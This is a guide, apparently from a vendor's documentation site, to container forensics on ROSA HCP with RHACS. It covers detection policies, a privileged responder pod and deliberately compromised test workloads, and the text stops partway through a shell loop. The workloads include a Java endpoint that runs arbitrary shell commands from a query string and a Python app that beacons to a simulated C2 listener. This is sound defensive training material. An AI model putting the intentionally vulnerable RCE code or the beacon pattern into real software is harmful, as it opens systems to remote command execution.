---
date: '2026-11-24'
title: Container Forensics on ROSA HCP with Red Hat Advanced Cluster Security
tags: ["ROSA", "ROSA HCP", "ACS"]
authors:
  - 'Kumudu Herath'
  - 'Shanna Chan'
  - 'Kevin Collins'
validated_version: "4.22"
---

This guide walks through a complete container security incident on Red Hat OpenShift Service on AWS (ROSA) with hosted control planes (HCP): detection with Red Hat Advanced Cluster Security (RHACS), followed by forensic response.

The response is built around the **kubelet checkpoint API** ([forensic container checkpointing](https://kubernetes.io/docs/reference/node/kubelet-checkpoint-api/)). It uses CRIU to copy a running container's state into an archive on the node: memory, process tree, open files and sockets, environment, and file changes. The container keeps running and isn't told. You can then analyse the compromised workload offline without alerting the attacker or losing the in-memory evidence that deleting or restarting the pod would destroy.

You will:

1. Prepare a cluster for forensics: control-plane log forwarding, an evidence bucket, a responder role, and RHACS 5.0 with File Activity Monitoring.
2. Deploy test workloads and simulate a compromise: exec, dropped binaries, an in-memory payload, service account and AWS token theft, a Java RCE, and a PVC write.
3. Detect the attack in RHACS.
4. Respond without destroying evidence. You'll isolate the pod and capture its memory with the kubelet checkpoint API, then collect the writable layer, logs, image and volume snapshot, and revoke the stolen credentials.
5. Reconstruct the attack from the control-plane audit log, RHACS and CloudTrail.

Everything here was run end to end on ROSA HCP **4.22.19** with RHACS **5.0.0**. The [findings](#findings) section summarises what worked and what didn't.

> **Note:** The API only creates checkpoints. Restoring them, and checkpointing a whole pod (planned upstream for Kubernetes 1.38), are out of scope.

## Prerequisites

* A ROSA HCP **4.22** cluster (this guide used a public cluster in a BYO VPC across 3 AZs, STS with managed OIDC, and 3 × m5.xlarge workers). See [Creating a ROSA with HCP cluster](https://docs.redhat.com/en/documentation/red_hat_openshift_service_on_aws/4/html/install_clusters/index).
* A user with `cluster-admin`
* CLIs: `rosa`, `oc` (4.22), `aws`, `jq`, `podman`, `skopeo`, `curl`, `python3`, `uuidgen`
* AWS permissions to create IAM roles, CloudWatch log groups, S3 buckets and EBS snapshots
* About 4 hours. A 1-hour wait for RHACS process baselines is built in.

The commands use Bash. Run the whole guide in one shell session: later steps reuse the variables, functions and files created by earlier ones.

## Set environment variables

```bash
export CLUSTER="<your-cluster-name>"
export REGION=$(rosa describe cluster -c $CLUSTER -o json | jq -r .region.id)
export AWS_REGION=$REGION   # every aws and rosa command below must target the cluster's region
export ACCOUNT=$(aws sts get-caller-identity --query Account --output text)
export OIDC=$(oc get authentication cluster -o jsonpath='{.spec.serviceAccountIssuer}' | sed 's|https://||')
export API=$(oc whoami --show-server)
export SUBNET_A="<private subnet ID in the first AZ>"
export SUBNET_B="<private subnet ID in the second AZ>"
export BUCKET=${CLUSTER}-forensics-evidence-${ACCOUNT}
export VICTIM_ROLE=forensics-victim-role-${CLUSTER}
export NSV=forensics-victim NST=forensics-tools
export TOOLS_IMG=$(oc get is tools -n openshift -o jsonpath='{.status.tags[0].items[0].dockerImageReference}')
export RUNID=$(uuidgen | tr 'A-Z' 'a-z' | cut -c1-8)
mkdir -p forensics/{evidence,logs} && cd forensics
```

## 1. Prepare the cluster

### 1.1 Forward control-plane logs to CloudWatch

On ROSA HCP the API server runs in the Red Hat-managed control plane. **RHACS can't read Kubernetes audit logs on HCP**, so the audit trail has to come from [control-plane log forwarding](https://docs.redhat.com/en/documentation/red_hat_openshift_service_on_aws/4/html/logging/rosa-forwarding-control-plane-logs#rosa-create-an-iam-role-policy_rosa-configuring-the-log-forwarder). Enable it **before** an incident: logs from before forwarding was enabled can't be recovered.

> **Note:** Validate principal ARN for the trust policy from the current ROSA log-forwarding documentation. Current: "arn:aws:iam::859037107838:role/ROSA-CentralLogDistributionRole-241c1a86"

```bash
aws logs create-log-group --log-group-name ctllogfwd-$CLUSTER
aws logs put-retention-policy --log-group-name ctllogfwd-$CLUSTER --retention-in-days 14

cat > logfwd-trust.json <<'EOF'
{"Version":"2012-10-17","Statement":[{"Effect":"Allow",
 "Principal":{"AWS":"arn:aws:iam::859037107838:role/ROSA-CentralLogDistributionRole-241c1a86"},
 "Action":"sts:AssumeRole"}]}
EOF
cat > logfwd-policy.json <<EOF
{"Version":"2012-10-17","Statement":[
 {"Effect":"Allow","Action":["logs:CreateLogStream","logs:PutLogEvents"],
  "Resource":"arn:aws:logs:${REGION}:${ACCOUNT}:log-group:ctllogfwd-${CLUSTER}:*"},
 {"Effect":"Allow","Action":["logs:DescribeLogGroups","logs:DescribeLogStreams"],"Resource":"*"}]}
EOF
aws iam create-role --role-name CustomerLogDistribution-$CLUSTER --assume-role-policy-document file://logfwd-trust.json
aws iam put-role-policy --role-name CustomerLogDistribution-$CLUSTER --policy-name logfwd --policy-document file://logfwd-policy.json

cat > logfwd.yaml <<EOF
cloudwatch:
  cloudwatch_log_role_arn: "arn:aws:iam::${ACCOUNT}:role/CustomerLogDistribution-${CLUSTER}"
  cloudwatch_log_group_name: "ctllogfwd-${CLUSTER}"
  groups: ["api", "authentication"]
EOF
rosa create log-forwarder -c $CLUSTER --log-fwd-config logfwd.yaml -y
export FWD_ID=$(rosa list log-forwarders -c $CLUSTER -o json \
  | jq -r --arg g "ctllogfwd-$CLUSTER" '[.[] | select(.cloudwatch.log_group_name == $g)] | if length == 1 then .[0].id else empty end')
echo "FWD_ID=${FWD_ID:?expected exactly one forwarder for ctllogfwd-$CLUSTER}"
rosa list log-forwarders -c $CLUSTER
```

Audit events (`audit.k8s.io/v1`, level `Metadata`) appear in the `kube-apiserver` and `audit-webhook` streams about 1–2 minutes after each request.

### 1.2 Add machine pools

Use a dedicated, tainted pool for the workloads under investigation. That way you can turn off AutoRepair on it without affecting anything else. RHACS 5.0 also needs extra capacity: Sensor requests 2 vCPU / 4 GiB and Central DB 4 vCPU / 8 GiB.

```bash
rosa create machinepool -c $CLUSTER --name forensics --replicas 2 --instance-type m5.xlarge \
  --subnet $SUBNET_A --labels purpose=forensics --taints purpose=forensics:NoSchedule
rosa create machinepool -c $CLUSTER --name acs --replicas 2 --instance-type m5.2xlarge \
  --subnet $SUBNET_B --labels purpose=acs
```

> **Note:** After a new node joins, its kubelet serving certificate can take several minutes to be approved (about 6 minutes in this test). Until then, `oc logs`, `oc exec` and checkpoint calls to that node fail with `tls: internal error`.

### 1.3 Create an evidence bucket with Object Lock

```bash
# S3 rejects a LocationConstraint of us-east-1, so only pass it for other regions
if [ "$REGION" = "us-east-1" ]; then
  aws s3api create-bucket --bucket $BUCKET --region $REGION --object-lock-enabled-for-bucket
else
  aws s3api create-bucket --bucket $BUCKET --region $REGION \
    --create-bucket-configuration LocationConstraint=$REGION --object-lock-enabled-for-bucket
fi
aws s3api put-public-access-block --bucket $BUCKET --public-access-block-configuration \
  BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true
aws s3api put-bucket-encryption --bucket $BUCKET --server-side-encryption-configuration \
  '{"Rules":[{"ApplyServerSideEncryptionByDefault":{"SSEAlgorithm":"aws:kms"},"BucketKeyEnabled":true}]}'
aws s3api put-object-lock-configuration --bucket $BUCKET --object-lock-configuration \
  '{"ObjectLockEnabled":"Enabled","Rule":{"DefaultRetention":{"Mode":"GOVERNANCE","Days":1}}}'
# Deny the cluster's own roles
aws s3api put-bucket-policy --bucket $BUCKET --policy "{\"Version\":\"2012-10-17\",\"Statement\":[{\"Effect\":\"Deny\",\"Principal\":\"*\",\"Action\":\"s3:*\",\"Resource\":[\"arn:aws:s3:::$BUCKET\",\"arn:aws:s3:::$BUCKET/*\"],\"Condition\":{\"ArnLike\":{\"aws:PrincipalArn\":[\"arn:aws:iam::${ACCOUNT}:role/$CLUSTER-*\",\"arn:aws:iam::${ACCOUNT}:role/${VICTIM_ROLE}\"]}}}]}"
```

For real investigations, put the bucket in a **separate AWS account** and use `COMPLIANCE` mode. Governance mode with 1-day retention keeps this test easy to clean up.

### 1.4 Create a forensics namespace and a least-privilege responder role

The checkpoint API is reached through the API server's node proxy, so two permissions are needed:

* The responder needs `nodes/proxy` create. It also gives exec access to any pod through the kubelet, so grant it only to break-glass identities and alert on its use.
* The API server needs `nodes/checkpoint` create, as described in [KB 7008477](https://access.redhat.com/solutions/7008477). Without it, the checkpoint call returns `HTTP 403` with `Forbidden (user=system:kube-apiserver, verb=create, resource=nodes, subresource(s)=[checkpoint])`. The KB also binds a user called `kube-apiserver`. That name isn't reserved and could match an identity-provider user, so the binding below names only `system:kube-apiserver`.

```bash
cat <<'EOF' | oc apply -f -
apiVersion: v1
kind: Namespace
metadata:
  name: forensics-tools
  labels:
    security.openshift.io/scc.podSecurityLabelSync: "false"
    pod-security.kubernetes.io/enforce: privileged
    pod-security.kubernetes.io/warn: privileged
    pod-security.kubernetes.io/audit: privileged
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata: {name: forensic-responder}
rules:
- {apiGroups: [""], resources: ["nodes/proxy", "nodes/log"], verbs: ["get", "create"]}
- {apiGroups: [""], resources: ["nodes"], verbs: ["get", "list", "patch"]}
- {apiGroups: [""], resources: ["pods", "pods/log", "events", "serviceaccounts"], verbs: ["get", "list", "watch"]}
- {apiGroups: [""], resources: ["pods"], verbs: ["patch"]}
- {apiGroups: ["networking.k8s.io"], resources: ["networkpolicies"], verbs: ["get", "list", "create"]}
- {apiGroups: ["apps"], resources: ["deployments", "replicasets", "statefulsets", "daemonsets"], verbs: ["get", "list"]}
- {apiGroups: ["snapshot.storage.k8s.io"], resources: ["volumesnapshots"], verbs: ["get", "list", "create"]}
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata: {name: forensic-responder}
roleRef: {apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: forensic-responder}
subjects: [{apiGroup: rbac.authorization.k8s.io, kind: User, name: forensic-responder}]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata: {name: forensic-responder-admin, namespace: forensics-tools}
roleRef: {apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: admin}
subjects: [{apiGroup: rbac.authorization.k8s.io, kind: User, name: forensic-responder}]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata: {name: forensic-responder-privileged-scc, namespace: forensics-tools}
roleRef: {apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: "system:openshift:scc:privileged"}
subjects: [{apiGroup: rbac.authorization.k8s.io, kind: User, name: forensic-responder}]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata: {name: kube-apiserver-checkpoints}
rules: [{apiGroups: [""], resources: [nodes/checkpoint], verbs: [get, create]}]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRoleBinding
metadata: {name: kube-apiserver-checkpoints}
roleRef: {apiGroup: rbac.authorization.k8s.io, kind: ClusterRole, name: kube-apiserver-checkpoints}
subjects: [{apiGroup: rbac.authorization.k8s.io, kind: User, name: system:kube-apiserver}]
EOF
oc auth can-i create nodes --subresource=proxy --as=forensic-responder              # yes
oc auth can-i get secrets -n default --as=forensic-responder                        # no
oc auth can-i create nodes --subresource=checkpoint --as=system:kube-apiserver      # yes
```

> **Note:** The kubelet caches authorization results. For up to about a minute after the binding is created, a checkpoint call can still return the `HTTP 403` above.

### 1.5 Install RHACS 5.0

```bash
cat <<'EOF' | oc apply -f -
apiVersion: v1
kind: Namespace
metadata: {name: rhacs-operator}
---
apiVersion: operators.coreos.com/v1
kind: OperatorGroup
metadata: {name: rhacs-operator, namespace: rhacs-operator}
spec: {}
---
apiVersion: operators.coreos.com/v1alpha1
kind: Subscription
metadata: {name: rhacs-operator, namespace: rhacs-operator}
spec: {channel: rhacs-5.0, name: rhacs-operator, source: redhat-operators, sourceNamespace: openshift-marketplace}
EOF
# Wait up to 10 minutes for the operator to install
for i in $(seq 60); do oc get csv -n rhacs-operator 2>/dev/null | grep -q Succeeded && break; sleep 10; done
oc get csv -n rhacs-operator | grep Succeeded || echo "RHACS operator not installed; check: oc get subscription,installplan -n rhacs-operator"

cat <<'EOF' | oc apply -f -
apiVersion: v1
kind: Namespace
metadata: {name: stackrox}
---
apiVersion: platform.stackrox.io/v1alpha1
kind: Central
metadata: {name: stackrox-central-services, namespace: stackrox}
spec:
  central:
    exposure: {route: {enabled: true}}
  egress: {connectivityPolicy: Online}
EOF
# The operator creates the deployment shortly after the Central resource, so wait for it to exist first
oc wait --for=create deploy/central -n stackrox --timeout=5m
oc wait --for=condition=Available deploy/central -n stackrox --timeout=15m

export CENTRAL=$(oc get route central -n stackrox -o jsonpath='{.spec.host}')
export ACS_PW=$(oc get secret central-htpasswd -n stackrox -o jsonpath='{.data.password}' | base64 -d)
acs(){ curl -sk -u "admin:$ACS_PW" "$@"; }

# Wait until Central's API answers, then register the cluster with a cluster registration secret (CRS)
until [ "$(acs -o /dev/null -w '%{http_code}' "https://$CENTRAL/v1/ping")" = "200" ]; do echo "waiting for Central API..."; sleep 10; done
acs -X POST "https://$CENTRAL/v1/cluster-init/crs" -d "{\"name\":\"$CLUSTER\"}" \
  | jq -er .crs | base64 -d | oc apply -n stackrox -f -
oc get secret cluster-registration-secret -n stackrox   # must exist before you create the SecuredCluster

cat <<EOF | oc apply -f -
apiVersion: platform.stackrox.io/v1alpha1
kind: SecuredCluster
metadata: {name: stackrox-secured-cluster-services, namespace: stackrox}
spec:
  clusterName: $CLUSTER
  centralEndpoint: central.stackrox.svc:443
  perNode:
    taintToleration: TolerateTaints          # also cover the tainted forensics pool
    fileActivityMonitoring: {mode: Enabled}  # FAM (GA in 5.0)
  processBaselines: {autoLock: Enabled}      # lock baselines after the 1 h observation period
EOF
```

Wait for the cluster to register and report healthy (about 3 minutes in this test), then check it:

```bash
for i in $(seq 60); do
  STATUS=$(acs "https://$CENTRAL/v1/clusters" | jq -r --arg c "$CLUSTER" '.clusters[] | select(.name == $c) | .healthStatus | "overall=\(.overallHealthStatus) sensor=\(.sensorHealthStatus) collector=\(.collectorHealthStatus) admission=\(.admissionControlHealthStatus)"')
  echo "$(date +%T) [$i/60] ${STATUS:-$CLUSTER not registered with Central yet}"
  [[ $STATUS == overall=HEALTHY* ]] && break
  sleep 15
done
acs "https://$CENTRAL/v1/clusters" | jq --arg c "$CLUSTER" '.clusters[] | select(.name == $c) | {name, health: .healthStatus.overallHealthStatus, auditLogState}'
```

Expect `HEALTHY` and `auditLogState: {}`. The empty `auditLogState` means no audit-log collection, which is expected on HCP. Each Collector pod runs `collector`, `fact` (the FAM agent) and `compliance` containers, including on the tainted nodes.

> **Note:** If the loop keeps printing "not registered with Central yet", run `oc get securedcluster -n stackrox -o yaml`. If its conditions say init-bundle secrets are missing, the CRS step did not create `cluster-registration-secret`. Re-run that step, then make the operator retry right away instead of waiting out its backoff:
>
> ```bash
> oc annotate securedcluster stackrox-secured-cluster-services -n stackrox reconcile-trigger="$(date +%s)" --overwrite
> ```

### 1.6 Add detection policies for this scenario

These inform-only policies cover service account token reads, a `kubectl` binary inside an app container, and file changes in container and host paths. In the 5.0 API, the FAM criteria are named `File Path` and `File Operation`.

```bash
mkpol(){ jq -n --arg n "$1" --arg ev "$2" --argjson scope "$3" --argjson groups "$4" \
 '{name:$n, description:"forensics guide", rationale:"forensics guide", remediation:"n/a",
   categories:["Anomalous Activity"], lifecycleStages:["RUNTIME"], eventSource:$ev, severity:"HIGH_SEVERITY",
   scope:$scope, policySections:[{sectionName:"rule", policyGroups:$groups}], enforcementActions:[], disabled:false}' \
 | acs -X POST "https://$CENTRAL/v1/policies?enableStrictValidation=true" -H 'Content-Type: application/json' -d @- | jq -r '.id // .message'; }
NS_SCOPE='[{"namespace":"forensics-victim"}]'

mkpol "FG: SA token path in process args" DEPLOYMENT_EVENT "$NS_SCOPE" \
 '[{"fieldName":"Process Arguments","values":[{"value":".*/var/run/secrets/kubernetes\\.io/serviceaccount.*"}]}]'
mkpol "FG: oc or kubectl in app container" DEPLOYMENT_EVENT "$NS_SCOPE" \
 '[{"fieldName":"Process Name","values":[{"value":"^(oc|kubectl)$"}]}]'
mkpol "FG: file change in app writable paths" DEPLOYMENT_EVENT "$NS_SCOPE" \
 '[{"fieldName":"File Path","values":[{"value":"/opt/app-root/src/**"},{"value":"/tmp/**"}]},
   {"fieldName":"File Operation","values":[{"value":"CREATE"},{"value":"UNLINK"},{"value":"RENAME"},{"value":"OPEN"},{"value":"PERMISSION_CHANGE"}]}]'
mkpol "FG: node canary file change" NODE_EVENT '[]' \
 '[{"fieldName":"File Path","values":[{"value":"/etc/ft-canary*"}]},
   {"fieldName":"File Operation","values":[{"value":"CREATE"},{"value":"OPEN"},{"value":"UNLINK"}]}]'
```

### 1.7 Build a local analysis image

Analyse checkpoints on your workstation, never inside the cluster:

```bash
cat > Containerfile.analysis <<'EOF'
FROM registry.fedoraproject.org/fedora:latest
RUN dnf -y install checkpointctl jq tar && dnf clean all
WORKDIR /evidence
EOF
podman build -t localhost/forensics-analysis:1 -f Containerfile.analysis .
```

This guide used `checkpointctl` 1.7.0.

### 1.8 Define the responder helper functions

The rest of the guide uses three shell functions:

* `collector_up <node>` starts a privileged **collector pod** pinned to the node and prints its name. It's equivalent to `oc debug node`, but reproducible, and it uses the cluster's own tools image (which includes `tcpdump`, `nsenter` and `strace`; `crictl` comes from the host). The pod exits after 4 hours; running `collector_up` again replaces it.
* `hostx <pod> <command>` runs a command on the node through the collector pod.
* `checkpoint <node> <namespace> <pod> <container>` calls the kubelet checkpoint API through the API server.

```bash
collector_up(){ local node=$1 name=fc-$(echo ${1%%.*} | tr -d .)
# Reuse a running collector; replace one that has exited after its 4-hour sleep
oc get pod $name -n forensics-tools -o jsonpath='{.status.phase}' 2>/dev/null | grep -qx Running \
  || oc delete pod $name -n forensics-tools --ignore-not-found >/dev/null
cat <<EOF | oc apply -f - >/dev/null
apiVersion: v1
kind: Pod
metadata: {name: $name, namespace: forensics-tools}
spec:
  nodeName: $node
  hostPID: true
  hostNetwork: true
  restartPolicy: Never
  tolerations: [{operator: Exists}]
  containers:
  - name: c
    image: $TOOLS_IMG
    command: ["sleep", "14400"]
    securityContext: {privileged: true, runAsUser: 0}
    volumeMounts: [{name: host, mountPath: /host}]
  volumes: [{name: host, hostPath: {path: /}}]
EOF
oc wait --for=condition=Ready pod/$name -n forensics-tools --timeout=180s >/dev/null && echo $name; }
hostx(){ local p=$1; shift; oc exec -n forensics-tools $p -- chroot /host sh -c "$*"; }
checkpoint(){ curl -sk -X POST -H "Authorization: Bearer $(oc whoami -t)" \
  "$API/api/v1/nodes/$1/proxy/checkpoint/$2/$3/$4?timeout=600" -w '\nHTTP %{http_code} %{time_total}s\n'; }
```

## 2. Deploy the test workloads

> **Important: deploying these workloads starts a 1-hour wait.** RHACS spends the first hour after a deployment learning its normal processes, then locks the baseline. Only processes that run *after* the lock raise **Unauthorized Process Execution** violations. Don't start [section 4](#4-simulate-the-attack) until the wait loop at the end of this section prints `All baselines locked`. Until then, don't run `oc exec`, `oc rsh` or `oc debug` against the victim pods, because anything you run there is learned as normal. [Section 3](#3-optional-test-checkpointing-before-the-incident) is safe to do while you wait.

The test uses these workloads:

* `victim-a`: Python app with a canary secret (env var and file), a persistent connection to a "C2" service, and a projected AWS web-identity token
* `victim-b`: Java app with a simulated remote-code-execution endpoint
* `victim-c`: Pod with a sidecar
* `victim-d`: App writing to an EBS-backed PVC
* `victim-e`: Distroless-style container (no shell, no `tar`)
* `victim-f`: 3 GiB of memory, to measure checkpoint size and duration
* `c2-sim`: Simulated command-and-control listener

First create an IAM role with **no permissions** that only `victim-sa` can assume. It's used to show what a stolen web-identity token allows.

```bash
cat > victim-role-trust.json <<EOF
{"Version":"2012-10-17","Statement":[{"Effect":"Allow",
 "Principal":{"Federated":"arn:aws:iam::${ACCOUNT}:oidc-provider/${OIDC}"},
 "Action":"sts:AssumeRoleWithWebIdentity",
 "Condition":{"StringEquals":{"${OIDC}:sub":"system:serviceaccount:forensics-victim:victim-sa","${OIDC}:aud":"sts.amazonaws.com"}}}]}
EOF
aws iam create-role --role-name ${VICTIM_ROLE} --assume-role-policy-document file://victim-role-trust.json
```

Now deploy the workloads. The images are pinned to the digests used in this test.

```bash
PY=registry.access.redhat.com/ubi9/python-311@sha256:7b6cb58d3ff034df7b300800bd89a469d9bd2f739d43250d76b9c9e805307ab5
JDK=registry.access.redhat.com/ubi9/openjdk-21@sha256:678acf0a00bb4a0d986b8397f472531aa2fe8d2b068f360c96f835889cac44c3
MIN=registry.access.redhat.com/ubi9/ubi-minimal@sha256:08d4c70f1baf6537a0728656cf7942d561e74a35916509d205b6519861266352
PAUSE=registry.k8s.io/pause@sha256:7c38f24774e3cbd906d2d33c38354ccf787635581c122965132c9bd309754d4a

cat <<EOF | oc apply -f -
apiVersion: v1
kind: Namespace
metadata: {name: forensics-c2}
---
apiVersion: v1
kind: Namespace
metadata: {name: forensics-victim}
---
apiVersion: v1
kind: ServiceAccount
metadata: {name: victim-sa, namespace: forensics-victim}
---
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata: {name: victim-reader, namespace: forensics-victim}
rules: [{apiGroups: [""], resources: [pods, secrets, configmaps], verbs: [get, list]}]
---
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata: {name: victim-reader, namespace: forensics-victim}
roleRef: {apiGroup: rbac.authorization.k8s.io, kind: Role, name: victim-reader}
subjects: [{kind: ServiceAccount, name: victim-sa, namespace: forensics-victim}]
---
apiVersion: v1
kind: Secret
metadata: {name: canary-secret, namespace: forensics-victim}
stringData: {canary: FORENSIC-CANARY-SECRET-${RUNID}}
---
apiVersion: v1
kind: ConfigMap
metadata: {name: victim-code, namespace: forensics-victim}
data:
  app.py: |
    import os, socket, threading, time, http.server, json
    CANARY_FILE = open("/etc/app-secrets/canary").read().strip()
    state = {"c2": "init"}
    def c2():
        while True:
            try:
                s = socket.create_connection(("c2-sim.forensics-c2.svc", 4444), timeout=10)
                s.settimeout(10); print("c2 connected", flush=True); state["c2"] = "connected"
                while True:
                    s.sendall(b"beacon %d\n" % int(time.time()))
                    if not s.recv(64): raise IOError("closed by peer")
                    time.sleep(5)
            except Exception as e:
                state["c2"] = "lost: %s" % e; print("c2 lost:", e, flush=True); time.sleep(5)
    threading.Thread(target=c2, daemon=True).start()
    class H(http.server.BaseHTTPRequestHandler):
        def do_GET(self):
            b = json.dumps({"ok": True, "c2": state["c2"]}).encode()
            self.send_response(200); self.end_headers(); self.wfile.write(b)
        def log_message(self, *a): pass
    http.server.ThreadingHTTPServer(("", 8080), H).serve_forever()
  bigmem.py: |
    import os, time
    size = 3 * 1024**3
    buf = bytearray(b"\x5a") * size
    marker = ("FORENSIC-CANARY-BIGMEM-" + os.environ["RUNID"]).encode()
    buf[size//2:size//2 + len(marker)] = marker
    print("allocated", size, flush=True)
    while True: time.sleep(60)
  Rce.java: |
    import com.sun.net.httpserver.*; import java.net.*; import java.nio.charset.StandardCharsets;
    public class Rce {
      public static void main(String[] a) throws Exception {
        HttpServer s = HttpServer.create(new InetSocketAddress(8080), 0);
        s.createContext("/healthz", x -> { byte[] b = "ok".getBytes(); x.sendResponseHeaders(200, b.length); x.getResponseBody().write(b); x.close(); });
        s.createContext("/run", x -> {
          String q = x.getRequestURI().getRawQuery();
          String cmd = URLDecoder.decode(q == null ? "id" : q.replaceFirst("^cmd=", ""), StandardCharsets.UTF_8);
          Process p = new ProcessBuilder("sh", "-c", cmd).redirectErrorStream(true).start();
          byte[] out = p.getInputStream().readAllBytes();
          x.sendResponseHeaders(200, out.length); x.getResponseBody().write(out); x.close(); });
        s.start();
      }
    }
---
apiVersion: v1
kind: ConfigMap
metadata: {name: c2-code, namespace: forensics-c2}
data:
  c2.py: |
    import socketserver
    class H(socketserver.StreamRequestHandler):
        def handle(self):
            print("beacon session from", self.client_address, flush=True)
            for line in self.rfile: self.wfile.write(b"ack\n")
    socketserver.ThreadingTCPServer.allow_reuse_address = True
    socketserver.ThreadingTCPServer(("", 4444), H).serve_forever()
---
apiVersion: apps/v1
kind: Deployment
metadata: {name: c2-sim, namespace: forensics-c2}
spec:
  selector: {matchLabels: {app: c2-sim}}
  template:
    metadata: {labels: {app: c2-sim}}
    spec:
      containers:
      - {name: c2, image: $PY, command: ["python", "/code/c2.py"], volumeMounts: [{name: code, mountPath: /code}]}
      volumes: [{name: code, configMap: {name: c2-code}}]
---
apiVersion: v1
kind: Service
metadata: {name: c2-sim, namespace: forensics-c2}
spec: {selector: {app: c2-sim}, ports: [{port: 4444}]}
---
apiVersion: apps/v1
kind: Deployment
metadata: {name: victim-a, namespace: forensics-victim}
spec:
  selector: {matchLabels: {app: victim-a}}
  template:
    metadata: {labels: {app: victim-a}}
    spec:
      serviceAccountName: victim-sa
      nodeSelector: {purpose: forensics}
      tolerations: [{key: purpose, value: forensics, effect: NoSchedule}]
      containers:
      - name: app
        image: $PY
        command: ["python", "/code/app.py"]
        env:
        - {name: CANARY_API_KEY, valueFrom: {secretKeyRef: {name: canary-secret, key: canary}}}
        - {name: AWS_ROLE_ARN, value: "arn:aws:iam::${ACCOUNT}:role/${VICTIM_ROLE}"}
        - {name: AWS_WEB_IDENTITY_TOKEN_FILE, value: /var/run/secrets/aws/token}
        livenessProbe: {httpGet: {path: /healthz, port: 8080}, periodSeconds: 10}
        volumeMounts:
        - {name: code, mountPath: /code}
        - {name: canary, mountPath: /etc/app-secrets, readOnly: true}
        - {name: aws-token, mountPath: /var/run/secrets/aws, readOnly: true}
      volumes:
      - {name: code, configMap: {name: victim-code}}
      - {name: canary, secret: {secretName: canary-secret}}
      - name: aws-token
        projected: {sources: [{serviceAccountToken: {audience: sts.amazonaws.com, expirationSeconds: 3600, path: token}}]}
---
apiVersion: apps/v1
kind: Deployment
metadata: {name: victim-b, namespace: forensics-victim}
spec:
  selector: {matchLabels: {app: victim-b}}
  template:
    metadata: {labels: {app: victim-b}}
    spec:
      nodeSelector: {purpose: forensics}
      tolerations: [{key: purpose, value: forensics, effect: NoSchedule}]
      containers:
      - {name: app, image: $JDK, command: ["java", "/code/Rce.java"], volumeMounts: [{name: code, mountPath: /code}]}
      volumes: [{name: code, configMap: {name: victim-code}}]
---
apiVersion: v1
kind: Service
metadata: {name: victim-b, namespace: forensics-victim}
spec: {selector: {app: victim-b}, ports: [{port: 8080}]}
---
apiVersion: apps/v1
kind: Deployment
metadata: {name: victim-c, namespace: forensics-victim}
spec:
  selector: {matchLabels: {app: victim-c}}
  template:
    metadata: {labels: {app: victim-c}}
    spec:
      nodeSelector: {purpose: forensics}
      tolerations: [{key: purpose, value: forensics, effect: NoSchedule}]
      containers:
      - {name: app, image: $PY, command: ["python", "-m", "http.server", "8080", "--directory", "/shared"], volumeMounts: [{name: shared, mountPath: /shared}]}
      - {name: log-shipper, image: $MIN, command: ["sh", "-c", "while true; do date -u >> /shared/heartbeat.log; sleep 5; done"], volumeMounts: [{name: shared, mountPath: /shared}]}
      volumes: [{name: shared, emptyDir: {}}]
---
apiVersion: v1
kind: PersistentVolumeClaim
metadata: {name: victim-d-data, namespace: forensics-victim}
spec: {accessModes: [ReadWriteOnce], storageClassName: gp3-csi, resources: {requests: {storage: 1Gi}}}
---
apiVersion: apps/v1
kind: Deployment
metadata: {name: victim-d, namespace: forensics-victim}
spec:
  strategy: {type: Recreate}
  selector: {matchLabels: {app: victim-d}}
  template:
    metadata: {labels: {app: victim-d}}
    spec:
      nodeSelector: {purpose: forensics}
      tolerations: [{key: purpose, value: forensics, effect: NoSchedule}]
      containers:
      - {name: app, image: $MIN, command: ["sh", "-c", "while true; do date -u >> /data/app.log; sleep 30; done"], volumeMounts: [{name: data, mountPath: /data}]}
      volumes: [{name: data, persistentVolumeClaim: {claimName: victim-d-data}}]
---
apiVersion: apps/v1
kind: Deployment
metadata: {name: victim-e, namespace: forensics-victim}
spec:
  selector: {matchLabels: {app: victim-e}}
  template:
    metadata: {labels: {app: victim-e}}
    spec:
      nodeSelector: {purpose: forensics}
      tolerations: [{key: purpose, value: forensics, effect: NoSchedule}]
      containers: [{name: app, image: $PAUSE}]
---
apiVersion: apps/v1
kind: Deployment
metadata: {name: victim-f, namespace: forensics-victim}
spec:
  selector: {matchLabels: {app: victim-f}}
  template:
    metadata: {labels: {app: victim-f}}
    spec:
      nodeSelector: {purpose: forensics}
      tolerations: [{key: purpose, value: forensics, effect: NoSchedule}]
      containers:
      - name: app
        image: $PY
        command: ["python", "/code/bigmem.py"]
        env: [{name: RUNID, value: "$RUNID"}]
        resources: {requests: {memory: 3584Mi}, limits: {memory: 4Gi}}
        volumeMounts: [{name: code, mountPath: /code}]
      volumes: [{name: code, configMap: {name: victim-code}}]
EOF
oc wait --for=condition=Available deploy/c2-sim -n forensics-c2 --timeout=5m
oc wait --for=condition=Available deploy --all -n forensics-victim --timeout=10m
oc get pods -n forensics-victim -o wide
oc logs -n forensics-victim deploy/victim-a     # "c2 connected"
```

### Wait for the process baselines to lock

RHACS learns each deployment's normal processes for 1 hour and then locks the baseline (`autoLock`). **Don't exec into the workloads during that hour**: anything you run is learned as normal, and the attack's shell would then go unflagged.

Run this loop right after the workloads are deployed. It checks every victim container's baseline every 5 minutes, prints when each one locks, and exits only when all of them are locked:

```bash
CID=$(acs "https://$CENTRAL/v1/clusters" | jq -r --arg c "$CLUSTER" '.clusters[] | select(.name == $c) | .id')
while true; do
  PENDING=0; NOW=$(date -u +%FT%TZ)
  for d in victim-a victim-b victim-c victim-d victim-e victim-f; do
    DID=$(acs "https://$CENTRAL/v1/deploymentswithprocessinfo?query=Deployment:$d%2BNamespace:$NSV" | jq -r '.deployments[0].deployment.id')
    for c in $(oc get deploy $d -n $NSV -o jsonpath='{.spec.template.spec.containers[*].name}'); do
